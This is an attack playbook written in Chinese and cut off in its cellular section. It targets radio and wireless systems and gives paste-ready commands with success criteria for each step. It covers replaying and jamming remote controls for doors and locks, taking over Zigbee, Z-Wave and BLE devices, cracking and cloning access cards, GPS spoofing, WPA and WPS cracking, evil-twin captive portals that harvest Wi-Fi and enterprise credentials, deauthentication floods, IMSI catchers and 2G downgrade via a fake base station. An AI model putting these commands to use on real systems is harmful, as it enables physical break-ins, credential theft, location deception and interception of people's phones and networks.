# 射频 / SDR / 无线深化作战卡

> 定位：原库射频域是 0（GPS 欺骗 0 / 433MHz 0 / WPA3 0 / BLE 0 / IMSI 0）。本卡补"从空气进"这一层：SDR 采集 → 协议解调 → 伪造/重放 → 落到门、锁、卡、终端、内网。
> 适用层：Sub-GHz 遥控（315/433/868）、LoRa、Zigbee、Z-Wave、BLE 与经典蓝牙、NFC/RFID、WiFi 2.4/5/6GHz、GPS L1、GSM/LTE 空口。
> 交付口径：每个手法固定三段 —— 硬件需求 / 可直接粘贴的完整命令 / 成功与失败判据。命令按 Kali-Debian 写，SDR 默认 RTL-SDR + HackRF，蜂窝默认 USRP B210 或 BladeRF 2.0。

## 一、SDR 基础
### 1 · 硬件选型：频率、带宽、收发三个维度定生死
**取舍点**：有没有发射（HackRF 起）、带宽够不够解调（LoRa 125 kHz 够用，WiFi 20 MHz 必须 ≥20 MS/s）、时钟稳不稳（GPS/蜂窝要 TCXO 或外接 10 MHz，RTL-SDR 便宜款漂 50 ppm，L1 载波直接跑飞）。

| 设备 | 频率范围 | 瞬时带宽 | 收发 | 位宽 | 接口 | 拿它干什么 |
|---|---|---|---|---|---|---|
| RTL-SDR v3（R820T2） | 24–1766 MHz | 2.4 MS/s（可 3.2） | 只收 | 8 bit | USB2 + TCXO 1 ppm | 433/315 抓包、rtl_433、GSM 只收、频谱扫描 |
| RTL-SDR v4（R828D） | 24–1766 MHz | 3.2 MS/s | 只收 | 8 bit | USB2 | 同上，短包更少丢 |
| HackRF One | 1 MHz–6 GHz | 20 MS/s | 半双工收发 | 8 bit | USB2 | 重放、GPS 欺骗、BLE/Zigbee 嗅探、WiFi 1/6 信道 |
| HackRF + PortaPack H2 | 同上 | 20 MS/s | 半双工 | 8 bit | 便携 | 现场无笔记本时录制/回放 |
| LimeSDR Mini 2.0 | 10 MHz–3.5 GHz | 40 MS/s | 全双工 1×1 | 12 bit | USB3 | 假 BTS、LoRa 双向 |
| LimeSDR USB | 100 kHz–3.8 GHz | 61.44 MS/s | 全双工 2×2 | 12 bit | USB3 | MIMO、LTE 实验网 |
| BladeRF 2.0 micro xA9 | 47 MHz–6 GHz | 61.44 MS/s | 全双工 2×2 | 12 bit | USB3 + FPGA | srsRAN、gr-lora、板上解调 |
| USRP B210 | 70 MHz–6 GHz | 56 MS/s | 全双工 2×2 | 12 bit | USB3 | osmocom/srsRAN 主力、EZ-Wave |
| USRP X310 | 10 MHz–6 GHz | 200 MS/s | 全双工 2×2 | 14 bit | 10GbE | 宽带捕获、多信道 |
| Flipper Zero | 300–928 MHz（CC1101） | 短包 | 收发 | — | 内置 | Sub-GHz 录制回放、NFC/RFID/iButton/IR/BLE |
| Proxmark3 RDV4 / Easy | 125 kHz / 13.56 MHz / 15693 | — | 收发+嗅探+模拟 | — | USB | 门禁卡全流程 |
| YARD Stick One（CC1111） | 300–928 MHz | 短包 | 收发 | — | USB | rfcat 脚本化收发、自定义调制 |
| CC2531 / ApiMote | 2.4 GHz 802.15.4 | — | 只收（ApiMote 可注入） | — | USB | Zigbee 嗅探 |
| Ubertooth One | 2.4 GHz | — | 只收 | — | USB | BLE 嗅探（经典蓝牙另配） |
| nRF52840 dongle | 2.4 GHz | — | 收发 | — | USB | BLE 抓包/仿冒（nRF Sniffer + Wireshark） |
| Alfa AWUS036AXML（MT7921AU） | 2.4/5/6 GHz | — | 收发 | — | USB3 | 6E monitor、hcxdumptool |
| Aeotec Z-Stick 700 / Zooz ZST10 | 908/868 MHz | — | 收发 | — | USB | Z-Wave 入网 + Zniffer 嗅探 |

```bash
rtl_test -t                                  # 判据：Found 1 device(s) + 打印 tuner gain 表
hackrf_info                                  # 判据：Board ID Number: 2 (HackRF One) + Firmware Version
SoapySDRUtil --probe="driver=lime"           # LimeSDR 通道/增益范围
SoapySDRUtil --probe="driver=uhd"            # USRP 采样率与子设备
bladeRF-cli -p                               # Backend/Serial/Firmware 三项都要出值
iw phy | grep -A6 'Band 4'                   # 6GHz 网卡判据：出现 5955–7115 MHz
```
**判据**：`rtl_test -t` 不出 "No supported devices found"；`hackrf_info` 的 Firmware 与 CLI 同代（版本错位就是 `hackrf_transfer` 报 "HackRF no response" 的首因）；`iw phy` 没有 Band 4 就说明这张网卡进不了 6 GHz。
### 2 · 软件栈：GNU Radio / gqrx / URH / inspectrum 各管一段
**硬件**：任意 SDR；离线分析只要 CPU。
```bash
sudo apt install gnuradio gqrx-sdr inspectrum sox csdr python3-numpy
pip install urh                              # Universal Radio Hunter
gnuradio-config-info --version               # 判据：3.10.x / 3.8.x 与 OOT 模块匹配
gqrx                                         # Input=Soapy/HackRF，Rate=2.4M，Freq=433.92M
grcc -o . lora_rx.grc && chmod +x lora_rx.py && ./lora_rx.py    # .grc → .py 无头跑
gqrx --remote                               # 默认 127.0.0.1:7356，telnet 进去 f 433.92e6 / m narrowfm / l 0
```
**判据**：`gnuradio-config-info --version` 与 `gr-lora_sdr` 编译时的版本一致（3.8 的 OOT 塞进 3.10 会在 import 时报 undefined symbol）；`grcc` 产物 import 无异常即流图可无头复用；gqrx 瀑布图上目标频点出现能量台阶而不是噪声起伏。
### 3 · 抓包与回放：先存 IQ，再谈协议
**硬件**：RTL-SDR（只收）/ HackRF（收+发）。
```bash
rtl_sdr -f 433920000 -s 2048000 -g 40 -n 20480000 gate.cu8       # -n 采样点数 = 2.048M×10s
rtl_fm -f 433.92M -M am -s 200k -r 48k - | sox -t raw -r 48k -e signed -b 16 -c 1 - gate.wav
rtl_power -f 430M:440M:25k -i 2 -e 120 sweep.csv                 # 能量扫描
csdr convert_u8_f < gate.cu8 > gate.cf32
inspectrum -r 2048000 -c 433920000 gate.cf32                     # burst 起止与调制形状
hackrf_transfer -r gate.iq -f 433920000 -s 2000000 -g 32 -l 40 -a 0 -n 4000000
hackrf_transfer -t gate.iq -f 433920000 -s 2000000 -x 40 -a 1 -R  # -R 循环发射
hackrf_sweep -f 400:1000 -w 100000 -1 -r wide.csv                 # 宽带底噪/异常信号
urh                                                              # GUI：File→Import 选 .cu8/.cf32
urh_cli -project gate.complex -import gate.cu8 -export gate_bits.txt
```
URH 固定动作序列：Analyze → Automatic modulation（OOK/ASK/FSK）→ Autodecode（Princeton/Came/EV1527）→ 解出 bit 长度 24/32 且 preamble 重复 → Record again 比对 → Generate 回放。
**判据**：`-n` 与文件大小对得上（`rtl_sdr` 1 字节/采样、`hackrf_transfer` 2 字节/采样，`ls -l` 差一个数量级说明采样率被降级）；`inspectrum` 里 burst 宽度 = 按键时长（OOK 典型 10–40 ms）；URH 两次自动解码出同一 bit 序列 = 可做模板。

## 二、常见射频协议
### 4 · 433 / 315 MHz：车库门、门铃、遥控插座
**硬件**：RTL-SDR（收）或 HackRF（收+发）；现成件 Flipper Zero / YARD Stick One。两个频点：433.92 MHz、315 MHz，调制几乎全是 OOK/ASK。
```bash
rtl_433 -f 433.92M -s 1024k -A                       # -A 分析模式：把未知信号打成脉冲
rtl_433 -f 433.92M -F json -M level -M noise         # 带电平与噪声底，方便算阈值
rtl_433 -f 315M -R 0 -X "n=door,m=OOK_PWM,s=350,l=1050,r=8000,g=1200,t=120"
rtl_sdr -f 433920000 -s 2048000 -g 40 -n 4096000 key1.cu8    # 按一次键录 2 秒
csdr convert_u8_f < key1.cu8 > key1.cf32
rfcat -r
d.setFreq(433920000); d.setMdmModulation(MOD_ASK_OOK); d.setMdmDRate(2000)
d.setMdmSyncMode(0); d.setMaxPower()
d.RFxmit(b'\xaa\xaa\xaa\xaa\xaa\x8e\xe8\xee\x8e\xee\xe8\xe0' * 6)     # preamble + 帧，重复 6 次
d.RFlisten()                                                          # 录一段原始码流
```
Flipper Zero：`Sub-GHz → Read` 存 `.sub`（内含 `Frequency: 433920000` / `Preset: FuriHalSubGhzPresetOok650Async` / `Protocol: Princeton` / `Bit: 24` / `Key: 00 00 00 00 00 9B 2C A8`），回放走 `Sub-GHz → Saved → Send`。
**判据**：目标动作（门开、铃响、插座咔哒）出现即通。**滚动码判据**：同一按键连录两次，URH 解出的 payload 不同（HCS301/Keeloq，计数器在跳），重放第一次的帧无效 —— 此时改干扰+重放（先压住遥控器上行，再放刚抓到那帧），或直接打接收端配对模式。
### 5 · LoRa：gr-lora_sdr 解 PHY，Join 流程是突破口
**硬件**：HackRF / USRP（BW125 只需 1 MS/s，RTL-SDR 也能收）；实验网再加 SX1302 网关（RAK5146）+ ChirpStack。
```bash
git clone https://github.com/tapparelj/gr-lora_sdr.git && cd gr-lora_sdr && mkdir build && cd build
cmake .. && make -j$(nproc) && sudo make install && sudo ldconfig
grcc -o . examples/lora_sdr_rx.grc && ./lora_sdr_rx.py        # 中心频点/SF/BW 在 grc 里改
rtl_sdr -f 868100000 -s 1000000 -g 40 -n 5000000 lora868.cu8 && csdr convert_u8_f < lora868.cu8 > lora868.cf32
inspectrum -r 1000000 -c 868100000 lora868.cf32               # 判据：125 kHz 的上升 chirp
mosquitto_sub -h localhost -t 'gateway/+/rx' -v | jq -r '.rxpk[0].data' | \
  while read b; do echo "$b" | base64 -d | xxd -g1; done       # 从网关 MQTT 拿原始 PHYPayload
git clone https://github.com/tanupoo/lorawan-parser && python3 lorawan-parser/parser.py -f <PHYPayload hex>
printf '\x20\x<密文30字节>' > joinaccept.bin
openssl enc -aes-128-ecb -d -K 00112233445566778899aabbccddeeff -nopad -in joinaccept.bin | xxd -g1
```
帧结构（判据全靠字段对齐）：`JoinRequest = MHDR(1)=0x00 | AppEUI(8,小端) | DevEUI(8,小端) | DevNonce(2) | MIC(4)`；`JoinAccept = MHDR(1)=0x20 | AES-128-ECB(AppKey) 加密的 (AppNonce(3)|NetID(3)|DevAddr(4)|DLSettings(1)|RxDelay(1)|CFList) | MIC(4)`；`数据上行 = MHDR | FHDR(DevAddr(4)|FCtrl(1)|FCnt(2)|FOpts) | FPort | FRMPayload | MIC(4)`。规范里 JoinAccept 是 encrypt(decrypt(x))，所以解密结果再 encrypt 一次才是明文。
**判据**：JoinRequest 永远可抓（明文、无鉴权）—— `MHDR=0x00`、DevEUI 固定、DevNonce 递增即确认 OTAA 上线；用 AppKey 解出的 JoinAccept 里 DevAddr 与后续上行 FHDR 的 DevAddr 一致 = 密钥链路自洽；重放旧 JoinAccept 无效（DevNonce 单调），判据是网关直接丢弃、不产生 Join Accept；DevNonce 表被灌满 = Join 泛洪生效。
### 6 · Zigbee：KillerBee 嗅探 + Touchlink 拆网
**硬件**：ApiMote（可注入）/ CC2531 或 CC2652（只收）。
```bash
git clone https://github.com/riverloopsec/killerbee.git && cd killerbee && sudo pip install .
zbid                                                     # 判据：列出 /dev/ttyUSB0 + firmware 版本
zbstumbler -i /dev/ttyUSB0 -c 11,15,20,25 -v             # PANID/EPID/信道
zbdump -i /dev/ttyUSB0 -c 15 -f zigbee_ch15.pcap         # Wireshark 直接开
zbwireshark -i /dev/ttyUSB0                              # 实时进 Wireshark
zbreplay -i /dev/ttyUSB0 -f zigbee_ch15.pcap -d 1        # 重放（开灯/开锁命令）
zbfind -i /dev/ttyUSB0 -e P -v                           # RSSI 定位
zbassocflood -i /dev/ttyUSB0 -c 15                       # 关联泛洪，打网关子表
cd /opt/zigbee2mqtt && npm start                         # 前端 8080，Touchlink 页 → Scan/Identify/Factory reset
```
**判据**：`zbstumbler` 出的 PANID 与 Wireshark 里 `ZigBee Beacon` 的 PANID 相同；`zbdump` 出现 NWK 层 cmd 0x01/0x02（Route Request/Reply）说明网络活着；Touchlink 第一信号是灯连闪 10 次，"Factory reset" 之后灯从原网关设备表消失 = 拆网成立（需 CC2652/CC1352，CC2531 做不了目标端）。失败判据：`Scan` 列表里干脆不出现该灯。
### 7 · Z-Wave：S0 密钥交换天生可嗅，S2 要 DSK
**硬件**：Z-Stick Gen5 / Zooz ZST10 + Z-Wave JS UI（含 Zniffer）；全空口嗅探走 EZ-Wave（USRP B210 + GNU Radio）。
```bash
docker run -d --restart=always -p 8091:8091 --device=/dev/ttyACM0 \
  -v zwave:/usr/src/app/store zwavejs/zwave-js-ui:latest
node -e "const {Driver}=require('zwave-js');(async()=>{
  const d=new Driver('/dev/ttyACM0',{securityKeys:{S0_Legacy:'<32位hex网络密钥>'}});
  d.on('error',e=>console.error(e)); await d.start();
  for(const [id,n] of d.controller.nodes) console.log(id,n.manufacturerId,n.productType,n.isSecure);
})()"
python3 - <<'PY'                                     # S0 密钥交换：Network Key 用全 0xAA 的 16 字节固定密钥加密
from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
ct = bytes.fromhex('<抓到的 18 字节密文>')[2:]
d = Cipher(algorithms.AES(b'\xaa'*16), modes.OFB(bytes.fromhex('<IV 8 字节>'+'00'*8))).decryptor()
print(d.update(ct).hex())                            # 出 16 字节 Network Key
PY
```
**判据**：S0 网络里抓到一次入网过程，就能在 Zniffer 里解出后续全部帧（判据：`Security Message Encapsulation` 明文里出现 `COMMAND_CLASS_*` 且 CRC16 通过）。S2 正好相反 —— 密钥走 Curve25519 ECDH，入网时设备要求输入 DSK 前 5 位（QR 码/贴纸），拿不到 DSK 只能看密文，这就是失败判据。
### 8 · BLE：枚举 GATT，写特征值，再考虑劫持
**硬件**：CSR 4.0 / nRF52840 dongle（枚举）；Micro:Bit 刷 btlejack 固件（嗅探/劫持）。
```bash
sudo hcitool lescan --duplicates                        # 判据：目标 MAC + 广播名
sudo hcitool lecc AA:BB:CC:DD:EE:FF
gatttool -b AA:BB:CC:DD:EE:FF -I
> connect
> primary                                               # 列 service
> characteristics                                       # 看 handle 与属性，重点是 write-without-response
> char-read-hnd 0x0016
> char-write-req 0x0018 01                              # 带响应写
> char-write-cmd 0x0018 01                              # 不带响应写（门锁/灯常用）
> notify 0x0019 on
sudo bettercap -iface hci0                              # ble.recon on → ble.show → ble.enum → ble.write → ble.sniff on
btlejack -d /dev/ttyACM0 -s                             # 扫出 Access Address 与 CRCInit
btlejack -d /dev/ttyACM0 -f 0xaf9a51d6 -s               # 锁 AA 嗅探，导出 pcap
btlejack -d /dev/ttyACM0 -f 0xaf9a51d6 -c               # -c 劫持，接管连接发 LL 帧
btlejack -d /dev/ttyACM0 -f 0xaf9a51d6 -j               # -j 干扰后强制重连
```
**判据**：`characteristics` 出现 `0x08`（write）或 `0x04`（write-no-response）= 可写；写入后设备物理动作（锁舌动、灯变色、电机转）即通。劫持成功：原主机掉线、你的 LL 帧被从机 ACK（btlejack 打 `CRC OK`）。失败判据：从机开 LE Secure Connections 且已绑定，`-c` 后被 `LL_TERMINATE` 拒绝。
### 9 · 蓝牙经典：BlueBorne 与 KNOB 的门槛在哪
**硬件**：带 BR/EDR 的适配器（CSR 8510 A10 兼容性最好）；KNOB 要两只适配器做中间人。
```bash
bluetoothctl
> power on
> scan on
> devices
> info AA:BB:CC:DD:EE:FF                                # Class/Icon 判断耳机、车机、打印机
> pair AA:BB:CC:DD:EE:FF
sdptool browse AA:BB:CC:DD:EE:FF                        # 枚举 SDP 服务（OBEX/HFP/SPP）
l2ping -c 4 -s 600 AA:BB:CC:DD:EE:FF                    # L2CAP 连通性
hcitool cc AA:BB:CC:DD:EE:FF                            # 只建 ACL，不配对
btmon -w hci.log                                        # HCI 全量日志 → Wireshark
git clone https://github.com/francozappa/knob           # KNOB：把密钥熵压到 1 字节后暴力 2^8
```
BlueBorne 门槛先判版本：Linux `uname -r` < 4.13 且 BlueZ < 5.47（CVE-2017-1000251 L2CAP 溢出）、Android < 8.0 未打 2017-09 补丁；无需配对、10 m 内、目标蓝牙可发现。
**判据（总）**：`sdptool browse` 返回服务记录 = BR/EDR 可达（未配对也能出列表就是 BlueBorne 的触达条件）；`l2ping` 有回包 = 双向；KNOB 判据是 `btmon` 里 `Link Key Notification` 的 entropy 字段被改写、且恢复出的密钥能解开后续 ACL 数据。
### 10 · NFC / RFID：Proxmark3 的 hf/lf 两条线
**硬件**：Proxmark3 Easy（RDV4 更稳）；mfoc 路线配 ACR122U / PN532。
```bash
pm3 --> hw version                                      # firmware 与 client 同版本
pm3 --> hw tune                                         # LF/HF 天线电压都要过 20 V
pm3 --> hf search                                       # 判卡型：Mifare Classic / DESFire / NTAG
pm3 --> hf 14a info                                     # UID/SAK/ATQA
pm3 --> hf mf autopwn                                   # 一条命令打完全部扇区 key + dump
pm3 --> hf mf chk --1k -f /usr/share/proxmark3/dictionaries/mfc_default_keys.dic
pm3 --> hf mf darkside                                  # 全加密卡恢复
pm3 --> hf mf nested --1k --blk 0 -a -k FFFFFFFFFFFF --tblk 4 -b -k FFFFFFFFFFFF
pm3 --> hf mf hardnested --blk 0 -a -k FFFFFFFFFFFF --tblk 4 -b -k FFFFFFFFFFFF
pm3 --> hf mf dump --1k                                 # 产出 hf-mf-<UID>-dump.bin
pm3 --> lf search                                       # EM4100 / HID Prox / Indala 自动判
pm3 --> lf em 410x_read
pm3 --> lf em 410x clone --id 0F0368568B                # 写 T5577 克隆 EM4100
pm3 --> lf hid clone --id 2006ABCDEF                    # HID Prox
sudo mfoc -O mifare.mfd                                 # PN532/ACR122U 路线，nested 全自动
sudo mfoc -P 500 -O mifare.mfd                          # 卡难读时加大探测次数
```
**判据**：`hf mf autopwn` 末尾 "found keys: A=16/16 B=16/16" 且 dump 为 1024（1K）/4096（4K）字节；`hf search` 报 `MIFARE DESFire` 或 `CPU card` = 扇区读不出，克隆路线作废。EM4100 判据最直白：克隆卡贴原读卡器读到同一 ID、门开。
### 11 · GPS 欺骗：gps-sdr-sim 生成，HackRF 发射
**硬件**：HackRF One（TCXO 版或外接 10 MHz 参考）+ 1575.42 MHz 天线 + 30–40 dB 衰减器（近距离直连不串会前端饱和）。RTL-SDR 只能验收到的影响。
```bash
git clone https://github.com/osqzss/gps-sdr-sim.git && cd gps-sdr-sim
gcc gpssim.c -lm -O3 -o gps-sdr-sim
curl -O https://igs.bkg.bund.de/root_ftp/IGS/BRDC/2024/001/BRDC00WRD_R_20240010000_01D_GN.rnx.gz
gunzip BRDC00WRD_R_20240010000_01D_GN.rnx.gz && mv BRDC00WRD_R_20240010000_01D_GN.rnx brdc0010.24n
./gps-sdr-sim -e brdc0010.24n -l 31.2304,121.4737,10 -b 8 -d 120 -o gpssim.bin     # 静止点
./gps-sdr-sim -e brdc0010.24n -x motion.csv -b 8 -d 300 -o gpsmove.bin             # 轨迹（lat,lon,alt 每行）
ls -l gpssim.bin                                        # 2.6e6×2×120 ≈ 624 MB
hackrf_transfer -t gpssim.bin -f 1575420000 -s 2600000 -a 1 -x 0 -R
sudo gpsd -N -D3 /dev/ttyACM0 && gpsmon
cgps -s
stty -F /dev/ttyACM0 9600 raw && stdbuf -oL cat /dev/ttyACM0 | grep -E '\$GP(GGA|RMC|GSA)'
ubxtool -p NAV-SVINFO -P 29.20                          # u-blox：C/N0 与卫星号
chronyc tracking && timedatectl                         # 系统时钟被拉偏的量
```
**判据**：30–90 秒内 `$GPGGA` 经纬度平滑移到目标点（±10 m）、卫星数 ≥ 5、`$GPRMC` 的 UTC 秒跳变、`chronyc tracking` 的 System time 偏移突增或突降。识破点：真实星座 C/N0 差异 >8 dB，欺骗信号全在 45±3 dB 且 HDOP 异常好（<0.8）；带 GNSS+IMU 融合的接收机会把 >50 m/s 的跳变当野值丢弃，位移就得用 `-x` 走渐变轨迹。

## 三、WiFi 深化
### 12 · WPA2/WPA3：PMKID 比四次握手快一个数量级
**硬件**：支持 monitor + 注入的网卡（AR9271 / MT7612U / MT7921AU）；破 hash 用 GPU。
```bash
sudo airmon-ng check kill && sudo airmon-ng start wlan0
sudo hcxdumptool -i wlan0mon -o pmkid.pcapng --enable_status=3 --tot=180      # 6.x
sudo hcxdumptool -i wlan0mon -w pmkid.pcapng --rds=1 -c 1,6,11,36,44,149      # 7.x
hcxpcapngtool -o hash.22000 -E essid.txt pmkid.pcapng
hashcat -m 22000 hash.22000 /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/best64.rule -w 4
hashcat -m 22000 hash.22000 -a 3 '?d?d?d?d?d?d?d?d'      # 8 位纯数字：手机号段/生日先跑
hashcat -m 22000 hash.22000 --show
iw dev wlan0 scan | grep -E 'SSID|RSN|Authentication suites|SAE|PSK'
git clone https://github.com/vanhoefm/dragondrain-and-time && cd dragondrain-and-time && make
sudo ./dragondrain -i wlan0mon -A AA:BB:CC:DD:EE:FF       # SAE commit 泛洪，打满 AP 的 SAE 队列
sudo ./dragontime  -i wlan0mon -A AA:BB:CC:DD:EE:FF       # 计时侧信道恢复 password
```
**判据**：`hcxpcapngtool` 输出 "PMKID(s) written to hash.22000"，每行形如 `WPA*01*<PMKID>*<AP MAC>*<STA MAC>*<ESSID hex>***`；`hashcat` 出 Status: Cracked 后 `--show` 给明文。SAE 侧：`dragondrain` 跑起来后在用客户端反复 "Authentication failed"（AP 资源被占）= DoS 成立；`dragontime` 要上千次采样、噪声大就收不出尖峰。SAE 握手丢不进 `-m 22000`（每个候选一次 ECC 推导），这是它与 WPA2 的分水岭。
### 13 · WPS：PixieDust 三十秒，PIN 爆破两天
**硬件**：同一张 monitor 网卡。
```bash
sudo wash -i wlan0mon -C                                 # 列表里 WPS Locked 必须是 No
sudo reaver -i wlan0mon -b AA:BB:CC:DD:EE:FF -vv -K 1 -d 1 -t 3 -T 5 -c 6     # -K 1 = PixieDust
sudo reaver -i wlan0mon -b AA:BB:CC:DD:EE:FF -vv -d 1 -t 3 -T 5 -c 6          # 常规 PIN 爆破
sudo bully wlan0mon -b AA:BB:CC:DD:EE:FF -c 6 -d -v 3 -P 12345670             # 已知 PIN 直连
sudo reaver -i wlan0mon -b AA:BB:CC:DD:EE:FF -vv -p 12345670 -c 6             # 验 PIN 并取 PSK
```
**判据**：PixieDust 成功输出 `[+] WPS PIN: '12345670'` 紧跟 `[+] WPS PSK: '<明文>'`，30 秒内完成；常规爆破先出 PIN 前 4 位、再出后 4 位（两段校验是结构性弱点）。失败判据：`wash` 显示 `WPS Locked: Yes`，或 PixieDust 打 `[!] WPS pin not found`（抗 PixieDust 的芯片/固件）。
### 14 · Evil Twin：hostapd-mana 一份配置打通 EAP 与 PSK
**硬件**：两张网卡（一张 AP、一张 monitor 或上行），或单卡 + 有线回程。
```bash
cat > mana.conf <<'EOF'
interface=wlan1
driver=nl80211
ssid=Corp-WiFi
hw_mode=g
channel=6
wpa=2
wpa_key_mgmt=WPA-EAP WPA-PSK
wpa_pairwise=CCMP
rsn_pairwise=CCMP
ieee8021x=1
eap_server=1
eap_user_file=/etc/hostapd-mana/hostapd.eap_user
auth_server_addr=127.0.0.1
auth_server_port=1812
auth_server_shared_secret=radsec
mana_wpe=1
mana_eapsuccess=1
mana_credout=/tmp/mana_creds.txt
enable_mana=1
EOF
printf 'interface=wlan1\ndhcp-range=10.0.0.10,10.0.0.200,12h\ndhcp-option=3,10.0.0.1\ndhcp-option=6,10.0.0.1\naddress=/#/10.0.0.1\n' > dnsmasq.conf
sudo hostapd-mana mana.conf -dd
sudo dnsmasq -C dnsmasq.conf --no-daemon
sudo bettercap -iface wlan1                              # set wifi.ap.ssid Corp-WiFi / wifi.ap on / wifi.ap.show
sudo wifiphisher -i wlan0 -e "Corp-WiFi" -p firmware-upgrade --handshake-capture hs.pcap
sudo wifiphisher -i wlan0 -e "Free Airport WiFi" -p oauth-login -nJ    # -nJ 不干扰，等客户端自己来
```
**判据**：`/tmp/mana_creds.txt` 出现 `username: password` 行（EAP 线），或 wifiphisher 面板显示提交的 PSK（PSK 线）；客户端自动连上并弹 captive portal = 诱导成立。失败判据：客户端校验证书（PEAP 配 CA 校验 + 域名），hostapd-mana 日志里 client 直接 deauth → 转 15 的中继或 16 的 Karma。
### 15 · 企业 WiFi（802.1X）：抓 MSCHAPv2 再离线破
**硬件**：一张 AP 网卡（hostapd-wpe / eaphammer）。
```bash
sudo hostapd-wpe /etc/hostapd-wpe/hostapd-wpe.conf -dd
# 客户端连上后终端打印： username: CORP\alice / challenge: 1f:2e:.. / response: 3a:4b:..
sudo asleap -C 1f:2e:3d:4c:5b:6a:79:88 -R 3a:4b:5c:6d:7e:8f:90:a1:b2:c3:d4:e5:f6:07:18:29 -W /usr/share/wordlists/rockyou.txt
git clone https://github.com/s0lst1c3/eaphammer && cd eaphammer && sudo ./kali-setup
sudo ./eaphammer -i wlan1 --essid Corp-WiFi --auth wpa-eap --creds
hashcat -m 5500 ntlmv1.txt /usr/share/wordlists/rockyou.txt
```
**判据**：`hostapd-wpe` 打出 challenge/response 对 = 已拿到可离线破的素材；`asleap` 输出 `password: <明文>` = 破开。`-m 5500` 要把 CHAP 对拼成 `user::domain:LM:NT:challenge` 行（8 字节 challenge 对 24 字节 response）。失败判据：客户端只做 EAP-TLS（双向证书），日志里只有 `TLS alert`，一个 challenge 都拿不到。
### 16 · Karma：回应任意 probe，等客户端自己送上门
**硬件**：一张 AP 网卡（hostapd-mana 的 `enable_mana`）。
```bash
# 在 14 的配置里打开
enable_mana=1
mana_loud=1
mana_macacl=1
sudo hostapd-mana mana.conf -dd 2>&1 | tee mana.log
grep -E 'MANA|probe|requested SSID' mana.log
```
**判据**：日志出现 `MANA: STA xx:xx:.. requested SSID 'OldCorpNet'` 且随后关联成功 —— 客户端把历史 SSID 的 probe 交给了我们，而我们从未配置过那个 SSID。失败判据：iOS 14+/Android 10+ 默认关自动加入 + 随机 MAC + 不 probe 隐藏网络，日志里只有零星广播 probe，无一关联。
### 17 · Deauth / Beacon Flood：先看有没有 PMF
**硬件**：monitor + 注入网卡。
```bash
sudo aireplay-ng -0 10 -a AA:BB:CC:DD:EE:FF -c 11:22:33:44:55:66 wlan0mon   # 定向踢一个客户端
sudo aireplay-ng -0 0  -a AA:BB:CC:DD:EE:FF wlan0mon                          # 持续广播
sudo mdk4 wlan0mon d -b blacklist.txt -c 6                                    # deauth
sudo mdk4 wlan0mon b -f ssid.txt -c 1,6,11                                    # beacon flood
sudo mdk4 wlan0mon a -a AA:BB:CC:DD:EE:FF                                     # auth 泛洪打关联表
sudo mdk4 wlan0mon p -t AA:BB:CC:DD:EE:FF -n 200                              # probe 泛洪
sudo mdk4 wlan0mon w -c 6                                                     # CSA 强制切信道
```
**判据**：客户端 `iw dev wlan0 link` 变 "Not connected"、`dmesg` 出现 `deauthenticating ... (Reason: 7=CLASS3_FRAME_FROM_NONASSOC_STA)`。失败判据：AP beacon 的 RSN 里 `MFPC=1`（802.11w 强制）时 deauth 被丢弃、掉线率不升，只剩 CSA 或 beacon 污染还有戏。
### 18 · WiFi 6 / 6E：新频段把老三样堵死了两个
**硬件**：6 GHz 网卡（MT7921AU / MT7922 / BE200），驱动要支持 6 GHz monitor。
```bash
iw phy | grep -A8 'Band 4'                     # 判据：5955–7115 MHz、25 个 20 MHz 信道
iw dev wlan0 scan freq 5955 6135 6535 6875
sudo iw dev wlan0 set channel 5955 HT20
sudo hcxdumptool -i wlan0mon -w w6e.pcapng -c 5955,6135 --rds=1
nmcli -f SSID,BSSID,CHAN,SECURITY dev wifi list     # 6E 一律 WPA3-SAE，无 WPA2 混合
```
攻击面四条（各带判据）：① SAE-only + PMF 强制 → `aireplay-ng -0` 后客户端仍连着，deauth/evil twin 老套路失效；② transition mode 退化 → AP 在 2.4/5 GHz 同时开 WPA2/WPA3 混合时走 12 的 PMKID，判据是 `hcxpcapngtool` 出 22000 行；③ OWE transition（开放网 + OWE 隐藏 SSID）→ `iw dev wlan0 scan` 看到同名开放 BSS 与 OWE BSS 成对出现，连开放那个即明文；④ PSC 行为指纹 → 客户端只扫 5/21/37 这批信道，`hcxdumptool` 驻留按 PSC 排。
**判据（总）**：`iw phy` 无 Band 4 = 网卡/驱动不支持，后三步全都做不了，先换硬件。

## 四、蜂窝网络
### 19 · IMSI Catcher：gr-gsm 只收，srsRAN 能拉人
**硬件**：USRP B210 / BladeRF 2.0 / LimeSDR（gr-gsm 只 RX；要发必须全双工机型）。
```bash
sudo apt install gr-gsm
grgsm_scanner -b GSM900                          # 判据：列出 ARFCN / MCC-MNC / LAC / CID
grgsm_livemon -f 935.2M -g 30                    # 下行收频
sudo wireshark -k -i lo -f 'udp port 4729'       # GSMTAP 直灌 Wireshark
sudo python3 IMSI-catcher.py -i lo               # Oros42/IMSI-catcher，自带 grgsm_livemon_headless
git clone https://github.com/srsran/srsRAN_4G && cd srsRAN_4G && mkdir build && cd build
cmake .. && make -j$(nproc) && sudo make install && sudo srsran_install_configs.sh user
srsepc ~/.config/srsran/epc.conf                 # mme_addr=127.0.1.100, gtp_bind_addr=127.0.1.1
srsenb ~/.config/srsran/enb.conf                 # mcc=001 mnc=01 dl_earfcn=2850
cat /tmp/srsepc_ue_db.csv                        # IMSI 落库
```
**判据**：Wireshark 出现 `GSMTAP / GSM CCCH / Paging Request`，`IMSI-catcher` 打出 IMSI–TMSI–IMEI 三元组即通。4G 侧判据是 `srsepc` 日志出现 `Attach Request` 并打印 IMSI；把响应改成 Attach Reject **cause #15 (No Suitable Cells In Tracking Area)** 后 UE 开始重选 2G/3G = 降级成立。失败判据：SIM 的 HPLMN 不在广播的 PLMN 列表里，UE 直接 Limited Service，一张 IMSI 都拿不到。
### 20 · 2G 降级攻击：gr-gsm 只是眼睛，osmocom-bb 才是手
**硬件**：osmocom-bb 路线要可刷 baseband 的旧手机（Motorola C118/C123）；或 osmo-trx + LimeSDR/USRP 直接当 BTS 射频。
```bash
grgsm_livemon -f 935.2M -g 30                    # 只收
sudo osmo-trx-lms -C /etc/osmocom/osmo-trx-lms.cfg
sudo osmo-bts-trx -c /etc/osmocom/osmo-bts-trx.cfg
sudo osmo-nitb -c /etc/osmocom/osmo-nitb.cfg     # 假 BTS 三件套
git clone https://github.com/osmocom/osmocom-bb && cd osmocom-bb/src && make -j$(nproc)
cd host/layer23 && ./mobile -i 127.0.0.1
